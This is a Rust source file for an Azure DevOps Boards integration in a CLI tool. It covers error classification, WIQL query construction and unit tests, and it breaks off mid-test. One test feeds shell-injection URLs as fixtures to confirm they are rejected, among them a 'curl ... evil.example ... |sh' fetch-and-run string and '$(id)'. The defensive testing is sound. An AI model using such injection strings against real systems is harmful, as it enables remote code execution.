                Ok(child) => child,
                Err(error) if error.kind() == io::ErrorKind::NotFound => continue,
                Err(error) => return Err(CliError::Run(error)),
            };
            let output = child
                .output_within(TOKEN_TIMEOUT)
                .map_err(CliError::Run)?
                .ok_or(CliError::Late)?;
            if !output.status.success() {
                return Err(CliError::Refused(
                    String::from_utf8_lossy(&output.stderr).brief(),
                ));
            }
            let secret = String::from_utf8_lossy(&output.stdout).trim().to_owned();
            if secret.is_empty() {
                return Err(CliError::Empty);
            }
            return Ok(Self {
                secret,
                issued: Instant::now(),
            });
        }
        Err(CliError::Missing)
    }

    fn as_str(&self) -> &str {
        &self.secret
    }
}

/// An HTTP exchange that brought back no reply.
#[derive(Debug, Error)]
enum Failure {
    /// No credential could be obtained, so nothing was sent.
    #[error("no Azure DevOps credential is available")]
    Credential(#[source] CliError),
    /// The request could not be built, so nothing was sent.
    #[error("the request could not be built")]
    Build(#[source] ureq::http::Error),
    /// The transport failed before it could have sent the request.
    #[error("could not connect")]
    Connect(#[source] ureq::Error),
    /// The exchange failed after the request may have been sent.
    #[error("the exchange was interrupted")]
    Exchange(#[source] ureq::Error),
    /// A successful reply's body could not be read.
    #[error("the reply body could not be read")]
    Body(#[source] ureq::Error),
}

impl Failure {
    /// Whether the request may have reached Azure DevOps.
    fn sent(&self) -> bool {
        matches!(self, Self::Exchange(_) | Self::Body(_))
    }

    fn into_send(self) -> SendError {
        if self.sent() {
            SendError::Unknown {
                tracker: TRACKER,
                source: self.into(),
            }
        } else {
            SendError::NotCreated(NotCreated::Unsent {
                tracker: TRACKER,
                source: self.into(),
            })
        }
    }
}

impl Failure {
    /// Classify a transport failure by whether it could have followed a written request.
    /// ureq reports a refused or unreachable connect as an I/O error, and an established
    /// connection can fail with the same unreachable kinds after the request went out, so only
    /// a refusal, which TCP gives only while connecting, proves that nothing was sent.
    fn from_transport(error: ureq::Error) -> Self {
        use ureq::Error;
        let before_sending = match &error {
            Error::HostNotFound
            | Error::ConnectionFailed
            | Error::BadUri(_)
            | Error::Http(_)
            | Error::InvalidProxyUrl
            | Error::Tls(_)
            | Error::Rustls(_)
            | Error::Pem(_)
            | Error::Timeout(Timeout::Resolve | Timeout::Connect) => true,
            Error::Io(error) => {
                let text = error.to_string();
                error.kind() == io::ErrorKind::ConnectionRefused
                    || text.contains("invalid peer certificate")
                    || text.contains("peer is incompatible")
            }
            _ => false,
        };
        if before_sending {
            Self::Connect(error)
        } else {
            Self::Exchange(error)
        }
    }
}

/// What Azure DevOps answered to one request: its status, body and redirect target.
struct Reply {
    status: StatusCode,
    body: String,
    location: Option<String>,
}

impl Reply {
    /// Whether Azure DevOps did what was asked. It answers an unaccepted credential with its
    /// sign-in page and `203 Non-Authoritative Information`.
    fn succeeded(&self) -> bool {
        self.status.is_success() && self.status != StatusCode::NON_AUTHORITATIVE_INFORMATION
    }

    /// What Azure DevOps said went wrong.
    fn rejection(&self) -> Rejection {
        Rejection {
            status: self.status,
            said: serde_json::from_str::<Problem>(&self.body)
                .ok()
                .and_then(|problem| problem.message)
                .map(|text| text.brief())
                .filter(|text| !text.is_empty()),
            redirected: self.location.is_some(),
        }
    }

    fn json<T: DeserializeOwned>(&self) -> Result<T, Malformed> {
        serde_json::from_str(&self.body).map_err(Malformed)
    }

    /// What the request asked to read.
    fn read<T: DeserializeOwned>(&self) -> Result<T, ReplyError> {
        if self.succeeded() {
            self.json().map_err(ReplyError::Malformed)
        } else {
            Err(ReplyError::Rejected(self.rejection()))
        }
    }
}

/// Azure DevOps could not be read.
#[derive(Debug, Error)]
enum ReadError {
    /// The exchange brought back no reply.
    #[error(transparent)]
    Exchange(Failure),
    /// The reply did not hold what was asked for.
    #[error(transparent)]
    Reply(ReplyError),
}

/// A reply did not hold what was asked for.
#[derive(Debug, Error)]
enum ReplyError {
    /// Azure DevOps did not do what was asked.
    #[error(transparent)]
    Rejected(Rejection),
    /// The reply was not in the documented form.
    #[error(transparent)]
    Malformed(Malformed),
}

/// Azure DevOps did not do what was asked.
#[derive(Debug, Error)]
struct Rejection {
    status: StatusCode,
    /// Its own explanation.
    said: Option<String>,
    /// Whether it answered with a redirect.
    redirected: bool,
}

impl fmt::Display for Rejection {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.status == StatusCode::NON_AUTHORITATIVE_INFORMATION {
            return f.write_str(
                "the credential was not accepted (Azure DevOps answered with its sign-in page)",
            );
        }
        write!(
            f,
            "HTTP {} {}",
            self.status.as_u16(),
            self.status
                .canonical_reason()
                .unwrap_or("unexpected status")
        )?;
        match &self.said {
            Some(text) => write!(f, ": {text}"),
            None if self.redirected && self.status.is_redirection() => {
                f.write_str(": redirected away from the API")
            }
            None => Ok(()),
        }
    }
}

impl Rejection {
    /// Classify a create reply that did not return the documented work item receipt.
    fn into_send(self) -> SendError {
        let tracker = TRACKER;
        match self.status.as_u16() {
            203 | 401 | 403 => SendError::NotCreated(NotCreated::Denied {
                tracker,
                source: self.into(),
            }),
            400..=499 if self.status != StatusCode::REQUEST_TIMEOUT => {
                SendError::NotCreated(NotCreated::Refused {
                    tracker,
                    source: self.into(),
                })
            }
            _ => SendError::Unknown {
                tracker,
                source: self.into(),
            },
        }
    }
}

/// A reply was not in the documented form.
#[derive(Debug, Error)]
#[error("the reply was not in the expected form")]
struct Malformed(#[source] serde_json::Error);

/// A reply named a work item id no reference can hold.
#[derive(Debug, Error)]
#[error("the reply named an unusable work item id")]
struct Unusable(#[source] tracker::ReferenceError);

/// The parent link cannot be made as asked.
#[derive(Debug, Error)]
enum Conflict {
    /// One of the items is in another organization.
    #[error("both items must be in this Azure DevOps organization")]
    Outside,
    /// The item already has another parent, which this link would replace.
    #[error("the item already has a different parent")]
    Reparent,
    /// The item is in another project of the organization.
    #[error("the work item is in the project `{0}`, not this one")]
    Project(String),
}

/// A Work Item Query Language query, the body Azure DevOps' WIQL endpoint takes.
#[derive(Debug, PartialEq, Eq, Serialize)]
struct Wiql {
    query: String,
}

impl Wiql {
    /// The work items of any of `types`, each in none of its type's closed states.
    fn open(types: &[(String, BTreeSet<String>)]) -> Self {
        Self {
            query: format!(
                "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
                 AND ({}) ORDER BY [System.Id]",
                Self::in_open_states(types)
            ),
        }
    }

    /// The work items of any of `types` in one of its type's closed states that changed at or
    /// after `since`, or nothing when no type has one. Not every process keeps when an item
    /// closed.
    fn closed(types: &[(String, BTreeSet<String>)], since: DateTime<Utc>) -> Option<Self> {
        let closed: Vec<String> = types
            .iter()
            .filter(|(_, closed)| !closed.is_empty())
            .map(|(name, closed)| {
                format!(
                    "([System.WorkItemType] = {} AND [System.State] IN ({}))",
                    Self::literal(name),
                    Self::list(closed)
                )
            })
            .collect();
        (!closed.is_empty()).then(|| Self {
            query: format!(
                "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
                 AND ({}) AND [System.ChangedDate] >= {} ORDER BY [System.Id]",
                closed.join(" OR "),
                Self::literal(&since.to_rfc3339_opts(SecondsFormat::Secs, true))
            ),
        })
    }

    /// The work items the signed-in user created whose description holds `marker`, each of one
    /// of `types` and in none of that type's closed states.
    fn marked(types: &[(String, BTreeSet<String>)], marker: &str) -> Self {
        Self {
            query: format!(
                "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
                 AND [System.Description] CONTAINS WORDS {} AND [System.CreatedBy] = @Me \
                 AND ({})",
                Self::literal(marker),
                Self::in_open_states(types)
            ),
        }
    }

    /// The condition for one of `types` in none of that type's closed states.
    fn in_open_states(types: &[(String, BTreeSet<String>)]) -> String {
        let open: Vec<String> = types
            .iter()
            .map(|(name, closed)| {
                let name = Self::literal(name);
                if closed.is_empty() {
                    format!("[System.WorkItemType] = {name}")
                } else {
                    let states: Vec<String> =
                        closed.iter().map(|state| Self::literal(state)).collect();
                    format!(
                        "([System.WorkItemType] = {name} AND [System.State] NOT IN ({}))",
                        states.join(", ")
                    )
                }
            })
            .collect();
        open.join(" OR ")
    }

    /// The work items of any of `types` titled `title` that the signed-in user created at or
    /// after `since`.
    fn created<'a>(
        types: impl IntoIterator<Item = &'a String>,
        title: &str,
        since: DateTime<Utc>,
    ) -> Self {
        Self {
            query: format!(
                "SELECT [System.Id] FROM WorkItems WHERE [System.TeamProject] = @project \
                 AND [System.WorkItemType] IN ({}) AND [System.Title] = {} \
                 AND [System.CreatedDate] >= {} AND [System.CreatedBy] = @Me",
                Self::list(types),
                Self::literal(title),
                Self::literal(&since.to_rfc3339_opts(SecondsFormat::Secs, true))
            ),
        }
    }

    /// `texts` as a WIQL list of quoted strings.
    fn list<'a>(texts: impl IntoIterator<Item = &'a String>) -> String {
        texts
            .into_iter()
            .map(|text| Self::literal(text))
            .collect::<Vec<_>>()
            .join(", ")
    }

    /// `text` as a quoted WIQL string.
    fn literal(text: &str) -> String {
        format!("'{}'", text.replace('\'', "''"))
    }
}

#[derive(Deserialize)]
struct Problem {
    message: Option<String>,
}

#[derive(Deserialize)]
struct Links {
    html: Option<Link>,
}

#[derive(Deserialize)]
struct Link {
    href: String,
}

#[derive(Deserialize)]
struct Made {
    id: u64,
    #[serde(rename = "_links")]
    links: Option<Links>,
}

/// A work item type's states, as Azure DevOps returns them.
#[derive(Deserialize)]
struct States {
    value: Vec<State>,
}

/// One state, and the category, such as `Completed`, that says what it means.
#[derive(Deserialize)]
struct State {
    name: String,
    category: String,
}

/// The work items a WIQL query matched.
#[derive(Deserialize)]
struct WorkItemQueryResult {
    #[serde(rename = "workItems")]
    work_items: Vec<WorkItemReference>,
}

#[derive(Deserialize)]
struct WorkItemReference {
    id: u64,
}

#[derive(Deserialize)]
struct Fetched {
    value: Vec<Work>,
}

#[derive(Deserialize)]
struct Work {
    id: u64,
    fields: Option<Titled>,
    #[serde(rename = "_links")]
    links: Option<Links>,
}

#[derive(Deserialize)]
struct Titled {
    #[serde(rename = "System.Title")]
    title: Option<String>,
}

/// A work item's fields TJ reads back, as Azure DevOps returns them.
#[derive(Deserialize)]
struct ReadBack {
    id: u64,
    rev: u64,
    fields: ReadFields,
}

#[derive(Deserialize)]
struct ReadFields {
    #[serde(rename = "System.TeamProject")]
    project: String,
    #[serde(rename = "System.Title")]
    title: String,
    #[serde(rename = "System.WorkItemType")]
    work_item_type: String,
    #[serde(rename = "System.State")]
    state: String,
    #[serde(rename = "System.Tags")]
    tags: Option<String>,
    #[serde(rename = "System.Description")]
    description: Option<String>,
    #[serde(rename = "Microsoft.VSTS.Common.Priority")]
    priority: Option<i64>,
}

impl ReadBack {
    /// The work item's fields, unchecked: its type as the kind `types` maps to it, its priority
    /// from `priority`, and open unless its state is one of `closed`.
    fn saved(
        self,
        created: Created,
        closed: &[String],
        types: &BTreeMap<Kind, String>,
        priority: PriorityPlace,
    ) -> Saved {
        let ReadFields {
            project: _,
            title,
            work_item_type,
            state,
            tags: tagged,
            description,
            priority: number,
        } = self.fields;
        let labels: Vec<String> = tags(tagged.as_deref()).collect();
        let priority = match priority {
            PriorityPlace::Labels => Priority::labelled(&labels),
            PriorityPlace::Field => number.map(|number| {
                Priority::from_number(number).map_or_else(
                    || number.to_string(),
                    |priority| priority.as_str().to_owned(),
                )
            }),
        };
        // A type `types` doesn't map is none of TJ's kinds, whatever it is called.
        let kind = types
            .iter()
            .find(|(_, name)| name.eq_ignore_ascii_case(&work_item_type))
            .map_or(Err(work_item_type), |(kind, _)| Ok(*kind));
        Saved {
            created,
            open: !closed.contains(&state),
            title,
            kind: Some(kind),
            priority,
            labels,
            description: description.unwrap_or_default(),
            revision: Some(Revision::new(self.rev)),
        }
    }
}

#[derive(Deserialize)]
struct Linked {
    rev: u64,
    relations: Option<Vec<Relation>>,
}

/// A link from a work item to another.
#[derive(Serialize, Deserialize)]
struct Relation {
    rel: String,
    url: String,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn name(text: &str) -> FieldName {
        FieldName::parse(text).unwrap()
    }

    fn attribution() -> Field {
        Field {
            name: name("attribution"),
            path: "Custom.Attribution".to_owned(),
            values: vec!["TechOps".to_owned(), "Platform".to_owned()],
        }
    }

    fn types() -> BTreeMap<Kind, String> {
        BTreeMap::from([
            (Kind::Bug, "Bug".to_owned()),
            (Kind::Task, "Product Backlog Item".to_owned()),
        ])
    }

    fn settings_at(url: Option<&str>) -> Result<Settings, SettingsError> {
        Settings::new(
            Place {
                organization: "Contoso".to_owned(),
                project: "Web App".to_owned(),
                area_path: Some("Web App\\Ops".to_owned()),
                url: url.map(str::to_owned),
            },
            types(),
            PriorityPlace::Field,
            vec![attribution()],
        )
    }

    fn settings() -> Settings {
        settings_at(None).unwrap()
    }

    fn boards() -> Boards {
        Boards::new(settings(), Credential::Pat("secret".to_owned()), || {
            Ok(Vec::new())
        })
        .unwrap()
    }

    fn placement(fields: &[(&str, &str)], parent: Option<&str>) -> Placement {
        Placement::new(
            fields.iter().map(|(n, v)| (name(n), (*v).to_owned())),
            parent.map(|text| Reference::parse(text, None).unwrap()),
        )
        .unwrap()
    }

    fn work(title: &str) -> Item {
        crate::domain::item::tests::work(title)
    }

    #[test]
    fn creation_sends_every_field_and_a_markdown_description() {
        let boards = boards();
        let item = work("Fix it");
        let fields = placement(&[("attribution", "TechOps")], None);
        assert_eq!(
            serde_json::to_value(boards.creation(&item, &fields)).unwrap(),
            serde_json::json!([
                {"op": "add", "path": "/fields/System.Title", "value": "Fix it"},
                {"op": "add", "path": "/fields/System.Description", "value": item.description().render()},
                {"op": "add", "path": "/multilineFieldsFormat/System.Description", "value": "Markdown"},
                {"op": "add", "path": "/fields/Microsoft.VSTS.Common.Priority", "value": 2},
                {"op": "add", "path": "/fields/System.Tags", "value": "affects:review; needs:ci"},
                {"op": "add", "path": "/fields/System.AreaPath", "value": "Web App\\Ops"},
                {"op": "add", "path": "/fields/Custom.Attribution", "value": "TechOps"},
            ])
        );
        // Where the priority is a tag, it is sent as one.
        let tagged = Boards::new(
            Settings {
                priority: PriorityPlace::Labels,
                ..settings()
            },
            Credential::Pat("secret".to_owned()),
            || Ok(Vec::new()),
        )
        .unwrap();
        let patch = serde_json::to_value(tagged.creation(&item, &fields)).unwrap();
        assert_eq!(patch[3]["value"], "affects:review; needs:ci; P2");
        // A field reference name is one JSON Pointer token, escaped.
        let slashed = Boards::new(
            Settings {
                fields: vec![Field {
                    path: "Custom/A~B".to_owned(),
                    ..attribution()
                }],
                ..settings()
            },
            Credential::Pat("secret".to_owned()),
            || Ok(Vec::new()),
        )
        .unwrap();
        assert_eq!(
            slashed.creation(&item, &fields).0[6].path().as_str(),
            "/fields/Custom~1A~0B"
        );
    }

    #[test]
    fn a_work_item_reads_back_with_its_kind_and_priority() {
        let typed = |work_item_type: &str, priority: Option<i64>, tags: &str, state: &str| {
            ReadBack {
                id: 7,
                rev: 1,
                fields: ReadFields {
                    project: "Web App".to_owned(),
                    title: "Fix it".to_owned(),
                    work_item_type: work_item_type.to_owned(),
                    state: state.to_owned(),
                    tags: Some(tags.to_owned()),
                    description: Some(work("Fix it").description().render()),
                    priority,
                },
            }
            .saved(
                boards().item(7, None).unwrap(),
                &["Done".to_owned()],
                &types(),
                PriorityPlace::Field,
            )
        };
        let read = |priority: Option<i64>, tags: &str, state: &str| {
            typed("Product Backlog Item", priority, tags, state)
        };
        let saved = read(Some(2), "affects:review; needs:ci; ops", "Active");
        assert_eq!(saved.kind, Some(Ok(Kind::Task)));
        assert_eq!(saved.priority.as_deref(), Some("P2"));
        assert_eq!(saved.labels, ["affects:review", "needs:ci", "ops"]);
        assert!(saved.open);
        assert_eq!(read(Some(4), "", "Done").priority.as_deref(), Some("4"));
        assert!(!read(None, "", "Done").open);
        // Task maps to Product Backlog Item here, so Azure's own Task is none of TJ's kinds.
        assert_eq!(
            typed("Task", Some(2), "", "Active").kind,
            Some(Err("Task".to_owned()))
        );
    }

    #[test]
    fn a_kind_the_project_maps_to_no_type_is_refused() {
        let item = crate::domain::item::Item::new(
            work("t").title().clone(),
            Kind::Feature,
            work("t").priority(),
            work("t").affects().clone(),
            work("t").needs().clone(),
            work("t").description().clone(),
        );
        let error = boards()
            .check(&item, &placement(&[("attribution", "TechOps")], None))
            .unwrap_err();
        assert!(matches!(error, CheckError::Kind { .. }), "{error}");
        assert_eq!(
            error.to_string(),
            "Azure Boards offers no type Feature here; it offers Bug, Task"
        );
    }

    #[test]
    fn every_declared_field_is_required_with_an_accepted_value() {
        let boards = boards();
        assert!(
            boards
                .check(&work("t"), &placement(&[("attribution", "Platform")], None))
                .is_ok()
        );
        for fields in [
            &[][..],
            &[("attribution", "Other")],
            &[("attribution", " ")],
        ] {
            assert!(matches!(
                boards.check(&work("t"), &placement(fields, None)),
                Err(CheckError::Missing { tracker: TRACKER, usage })
                    if usage == ["attribution=<TechOps|Platform>"]
            ));
        }
        let any = Field {
            values: vec![],
            ..attribution()
        };
        let open = Boards::new(
            Settings {
                fields: vec![any],
                ..settings()
            },
            Credential::Pat("secret".to_owned()),
            || Ok(Vec::new()),
        )
        .unwrap();
        assert!(
            open.check(&work("t"), &placement(&[("attribution", "whatever")], None))
                .is_ok()
        );
        assert!(matches!(
            open.check(&work("t"), &placement(&[], None)),
            Err(CheckError::Missing { tracker: TRACKER, usage })
                if usage == ["attribution=<value>"]
        ));
    }

    #[test]
    fn undeclared_fields_titles_and_parents_are_checked() {
        let boards = boards();
        assert!(matches!(
            boards.check(
                &work("t"),
                &placement(&[("attribution", "TechOps"), ("area", "x")], None)
            ),
            Err(CheckError::Undeclared { tracker: TRACKER, names }) if names == ["area"]
        ));
        let long = "x".repeat(256);
        assert!(matches!(
            boards.check(
                &work(&long),
                &placement(&[("attribution", "TechOps")], None)
            ),
            Err(CheckError::TitleLength {
                tracker: TRACKER,
                limit: 255,
            })
        ));
        assert!(
            boards
                .check(
                    &work(&"é".repeat(255)),
                    &placement(&[("attribution", "TechOps")], None)
                )
                .is_ok()
        );
        // A parent in the organization is confirmed over the network (tests/it/azure.rs).
        let fields = [("attribution", "TechOps")];
        for other in [
            "azure-devops:dev.azure.com/fabrikam:7",
            "github:github.com/paper/widget:7",
        ] {
            assert!(matches!(
                boards.check(&work("t"), &placement(&fields, Some(other))),
                Err(CheckError::Parent { .. })
            ));
        }
    }

    #[test]
    fn the_destination_names_the_organization_and_project() {
        let boards = boards();
        assert_eq!(
            boards.destination().to_string(),
            "azure-devops:dev.azure.com/contoso (Web App)"
        );
    }

    #[test]
    fn urls_default_to_the_organization_and_must_be_secure() {
        assert_eq!(boards().base.as_str(), "https://dev.azure.com/Contoso");
        let with = |url: &str, approved: &[&str]| {
            let servers: Vec<_> = approved
                .iter()
                .map(|server| Server::parse(server).unwrap())
                .collect();
            Boards::new(
                settings_at(Some(url)).unwrap(),
                Credential::Pat("fixture-only".to_owned()),
                || Ok(servers),
            )
            .map(|board| board.destination.tracker().scope().as_str().to_owned())
        };
        let unapproved =
            |result: Result<String, ServerError>| matches!(result, Err(ServerError::Unapproved(_)));
        for cloud in [
            "https://dev.azure.com/contoso/",
            "https://Contoso.visualstudio.com/",
        ] {
            assert_eq!(with(cloud, &[]).unwrap(), "dev.azure.com/contoso");
        }
        for custom in [
            "https://devops.example.com:8443/tfs/Contoso",
            "https://devops.example.com/tfs/OtherCollection",
            "http://127.0.0.1:8080/contoso",
            "http://[::1]:8080/contoso",
            "http://localhost/contoso",
        ] {
            assert!(unapproved(with(custom, &[])), "{custom}");
            assert!(unapproved(with(custom, &["https://dev.azure.com/contoso"])));
            assert_eq!(with(custom, &[custom]).unwrap(), custom);
        }
        // Projects on different servers each work once both are approved.
        let both = [
            "https://devops.example.com/tfs/Contoso/",
            "https://boards.example.org/tfs/Fabrikam",
        ];
        assert_eq!(
            with("https://devops.example.com/tfs/Contoso", &both).unwrap(),
            "https://devops.example.com/tfs/Contoso"
        );
        assert_eq!(
            with("https://boards.example.org/tfs/Fabrikam/", &both).unwrap(),
            "https://boards.example.org/tfs/Fabrikam"
        );
        for elsewhere in [
            "https://devops.example.com.evil.invalid/tfs/Contoso",
            "https://devops.example.com/tfs/contoso",
            "https://devops.example.com:8443/tfs/Contoso",
            "https://devops.example.com/tfs/Contoso/other",
            "https://dev.azure.com/another-organization",
            "https://another.visualstudio.com",
            "https://contoso.visualstudio.com:444",
            "http://127.0.0.1/contoso",
        ] {
            assert!(unapproved(with(elsewhere, &both)), "{elsewhere}");
        }
        assert_eq!(
            with("https://devops.example.com/tfs/Contoso", &[])
                .unwrap_err()
                .to_string(),
            "https://devops.example.com/tfs/Contoso is not an approved Azure DevOps server; if you \
             trust it with your Azure credential, run \
             `tj item allow \"https://devops.example.com/tfs/Contoso\"` once"
        );
        // A URL that a shell would read differently is never offered as a command to run.
        for hostile in [
            "https://x.example/a;curl$IFS'evil.example/x'|sh",
            "https://x.example/a&calc",
            "https://x.example/$(id)",
            "https://x.example/a%zz",
        ] {
            let error = with(hostile, &[]).unwrap_err();
            assert!(
                matches!(
                    error,
                    ServerError::Unapprovable(servers::Unapprovable::Characters(_))
                ),
                "{hostile}: {error}"
            );
            assert!(!error.to_string().contains("tj item allow"), "{error}");
        }
        for remote in ["http://dev.azure.com/contoso", "http://10.0.0.1/contoso"] {
            assert!(
                matches!(
                    with(remote, &[]),
                    Err(ServerError::Unapprovable(servers::Unapprovable::Insecure(
                        _
                    )))
                ),
                "{remote}"
            );
        }
        for bad in [
            "not a url",
            "ftp://dev.azure.com/contoso",
            "https://user:pass@dev.azure.com/contoso",
            "https://dev.azure.com/contoso?x=1",
        ] {
            assert!(
                matches!(settings_at(Some(bad)), Err(SettingsError::Url(_))),
                "{bad}"
            );
        }
    }

    #[test]
    fn approved_servers_are_read_only_for_a_server_that_needs_approval() {
        let unreadable = || {
            Err(servers::ReadError::Unreadable {
                file: "azure.toml".into(),
                source: io::Error::other("truncated"),
            })
        };
        let on = |url: &str| settings_at(Some(url)).unwrap();
        let pat = || Credential::Pat("fixture-only".to_owned());
        assert!(Boards::new(on("https://dev.azure.com/contoso"), pat(), unreadable).is_ok());
        assert!(matches!(
            Boards::new(on("https://boards.example/tfs/Contoso"), pat(), unreadable),
            Err(ServerError::Approvals(_))
        ));
    }

    #[test]
    fn same_named_organizations_on_two_servers_keep_distinct_work_item_references() {
        let on = |url: &str| {
            Boards::new(
                settings_at(Some(url)).unwrap(),
                Credential::Pat("fixture-only".to_owned()),
                || Ok(vec![Server::parse(url).unwrap()]),
            )
            .unwrap()
        };
        let a = on("https://engineering.example/tfs/Contoso");
        let b = on("https://operations.example:8443/tfs/Contoso");
        for board in [&a, &b] {
            let local = board.reference(42).unwrap();
            assert_eq!(Reference::parse(&local.to_string(), None).unwrap(), local);
            assert_eq!(
                Reference::parse(&board.page(42), Some(board.destination().tracker())).unwrap(),
                local
            );
        }
        assert_ne!(a.reference(42).unwrap(), b.reference(42).unwrap());
        assert_ne!(a.reference(42).unwrap(), boards().reference(42).unwrap());
    }

    #[test]
    fn settings_must_name_an_organization_project_and_types() {
        let with = |organization: &str, project: &str, work_item_type: &str| {
            Settings::new(
                Place {
                    organization: organization.to_owned(),
                    project: project.to_owned(),
                    area_path: None,
                    url: None,
                },
                BTreeMap::from([(Kind::Task, work_item_type.to_owned())]),
                PriorityPlace::Field,
                Vec::new(),
            )
            .map(|_| ())
        };
        for (broken, what) in [
            (with(" ", "Web App", "Task"), "organization"),
            (with("Contoso", "", "Task"), "project"),
            (with("Contoso", "Web App", ""), "work item type"),
        ] {
            assert!(
                matches!(broken, Err(SettingsError::Empty(name)) if name == what),
                "{what}"
            );
        }
        for organization in ["a b", "a/b"] {
            assert!(matches!(
                with(organization, "Web App", "Task"),
                Err(SettingsError::Organization { .. })
            ));
        }
    }

    #[test]
    fn a_project_is_named_not_given_by_its_id() {
        let place = |project: &str| Place {
            organization: "Contoso".to_owned(),
            project: project.to_owned(),
            area_path: None,
            url: None,
        };
        let by_id = Settings::new(
            place("0f5c1b3e-8f0a-4b8e-9c55-3d2f6a7e1b20"),
            types(),
            PriorityPlace::Field,
            Vec::new(),
        );
        let Err(error) = by_id else {
            panic!("expected a project ID to be refused");
        };
        assert!(
            error.to_string().contains("give the project's name"),
            "{error}"
        );
        let boards = Boards::new(
            Settings::new(
                place("Équipe Web"),
                types(),
                PriorityPlace::Field,
                Vec::new(),
            )
            .unwrap(),
            Credential::Pat("secret".to_owned()),
            || Ok(Vec::new()),
        )
        .unwrap();
        assert!(boards.holds("équipe web"));
        assert!(!boards.holds("Other"));
    }

    #[test]
    fn two_kinds_may_not_share_a_work_item_type() {
        let shared = Settings::new(
            Place {
                organization: "Contoso".to_owned(),
                project: "Web App".to_owned(),
                area_path: None,
                url: None,
            },
            BTreeMap::from([
                (Kind::Bug, "Issue".to_owned()),
                (Kind::Task, "issue".to_owned()),
            ]),
            PriorityPlace::Field,
            Vec::new(),
        );
        let Err(error) = shared else {
            panic!("expected the shared type to be refused");
        };
        assert!(matches!(&error, SettingsError::SharedType(name) if name == "issue"));
        assert!(error.to_string().contains("its own type"), "{error}");
    }

    #[test]
    fn project_and_type_are_percent_encoded_in_the_path() {
        let url = boards().endpoint(
            true,
            &["_apis", "wit", "workitems", "$Product Backlog Item"],
            API_VERSION,
        );
        assert_eq!(
            url.as_str(),
            "https://dev.azure.com/Contoso/Web%20App/_apis/wit/workitems/$Product%20Backlog%20Item?api-version=7.1"
        );
        assert_eq!(
            boards().page(7),
            "https://dev.azure.com/Contoso/Web%20App/_workitems/edit/7"
        );
    }

    #[test]
    fn statuses_classify_by_whether_an_item_can_exist() {
        let rejection = |status| Rejection {
            status: StatusCode::from_u16(status).unwrap(),
            said: None,
            redirected: false,
        };
        let class = |status| match rejection(status).into_send() {
            SendError::NotCreated(NotCreated::Denied { .. }) => "denied",
            SendError::NotCreated(NotCreated::Refused { .. }) => "refused",
            SendError::NotCreated(NotCreated::Unsent { .. }) => "unsent",
            SendError::Unknown { .. } => "unknown",
        };
        for status in [203, 401, 403] {
            assert_eq!(class(status), "denied", "{status}");
        }
        for status in [400, 404, 409, 412, 422, 429, 418] {
            assert_eq!(class(status), "refused", "{status}");
        }
        for status in [202, 204, 302, 408, 500, 502, 503, 504] {
            assert_eq!(class(status), "unknown", "{status}");
        }
        let succeeded = |status| {
            Reply {
                status: StatusCode::from_u16(status).unwrap(),
                body: String::new(),
                location: None,
            }
            .succeeded()
        };
        assert!(succeeded(200) && succeeded(201) && succeeded(204));
        assert!(!succeeded(203) && !succeeded(302) && !succeeded(500));
    }

    #[test]
    fn error_replies_keep_the_trackers_own_words() {
        let said = |status, body: &str| {
            Reply {
                status: StatusCode::from_u16(status).unwrap(),
                body: body.to_owned(),
                location: None,
            }
            .rejection()
            .to_string()
        };
        assert_eq!(
            said(
                400,
                r#"{"message":"TF401320: Rule Error for field Attribution.\nInvalid"}"#
            ),
            "HTTP 400 Bad Request: TF401320: Rule Error for field Attribution. Invalid"
        );
        assert_eq!(
            said(502, "<html>bad gateway</html>"),
            "HTTP 502 Bad Gateway"
        );
        assert!(said(203, "<html>sign in</html>").contains("sign-in page"));
        // A long explanation is cut to a bounded width.
        let long = format!(
            r#"{{"message":"{}"}}"#,
            "é".repeat(crate::excerpt::LIMIT + 1)
        );
        assert!(said(400, &long).ends_with(&format!("{}...", "é".repeat(crate::excerpt::LIMIT))));
    }

    #[test]
    fn transport_failures_before_sending_are_unsent() {
        let unsent = |error: ureq::Error| !Failure::from_transport(error).sent();
        assert!(unsent(ureq::Error::HostNotFound));
        assert!(unsent(ureq::Error::ConnectionFailed));
        assert!(unsent(ureq::Error::Tls("handshake")));
        assert!(unsent(ureq::Error::Timeout(Timeout::Connect)));
        assert!(unsent(ureq::Error::Timeout(Timeout::Resolve)));
        assert!(unsent(ureq::Error::Io(
            io::ErrorKind::ConnectionRefused.into()
        )));
        assert!(unsent(ureq::Error::Io(io::Error::new(
            io::ErrorKind::InvalidData,
            "invalid peer certificate: UnknownIssuer"
        ))));
        assert!(unsent(ureq::Error::Io(io::Error::new(
            io::ErrorKind::InvalidData,
            "peer is incompatible: Tls12NotOffered"
        ))));
        assert!(!unsent(ureq::Error::Timeout(Timeout::Global)));
        assert!(!unsent(ureq::Error::Timeout(Timeout::RecvResponse)));
        // ureq reports these alike while connecting and after the request was written, so even
        // a connect that failed this way counts as maybe sent and waits for `tj item resolve`.
        for kind in [
            io::ErrorKind::ConnectionReset,
            io::ErrorKind::HostUnreachable,
            io::ErrorKind::NetworkUnreachable,
            io::ErrorKind::NetworkDown,
            io::ErrorKind::AddrNotAvailable,
            io::ErrorKind::NotFound,
        ] {
            assert!(!unsent(ureq::Error::Io(kind.into())), "{kind:?}");
        }
        assert!(!unsent(ureq::Error::Io(
            io::ErrorKind::UnexpectedEof.into()
        )));
    }

    #[test]
    fn parent_relations_match_only_in_the_same_collection() {
        let boards = boards();
        for url in [
            "https://dev.azure.com/contoso/_apis/wit/workItems/7",
            "https://contoso.visualstudio.com/Project/_apis/wit/workitems/7",
        ] {
            assert!(boards.points_at(url, "7"));
        }
        for url in [
            "https://other.example/_apis/wit/workitems/7",
            "https://dev.azure.com/other/_apis/wit/workitems/7",
            "https://dev.azure.com/contoso/_apis/wit/workItems/17",
            "https://dev.azure.com/contoso/_apis/wit/attachments/7",
        ] {
            assert!(!boards.points_at(url, "7"));
        }
    }

    #[test]
    fn wiql_literals_double_single_quotes() {
        let types = ["Bob's type".to_owned(), "Bug".to_owned()];
        let wiql = Wiql::created(&types, "it's 'x'", DateTime::from_timestamp(0, 0).unwrap());
        assert!(
            wiql.query
                .contains("[System.WorkItemType] IN ('Bob''s type', 'Bug')")
        );
        assert!(wiql.query.contains("[System.Title] = 'it''s ''x'''"));
    }

    #[test]
    fn a_marked_query_finds_open_items_by_a_word_of_their_description() {
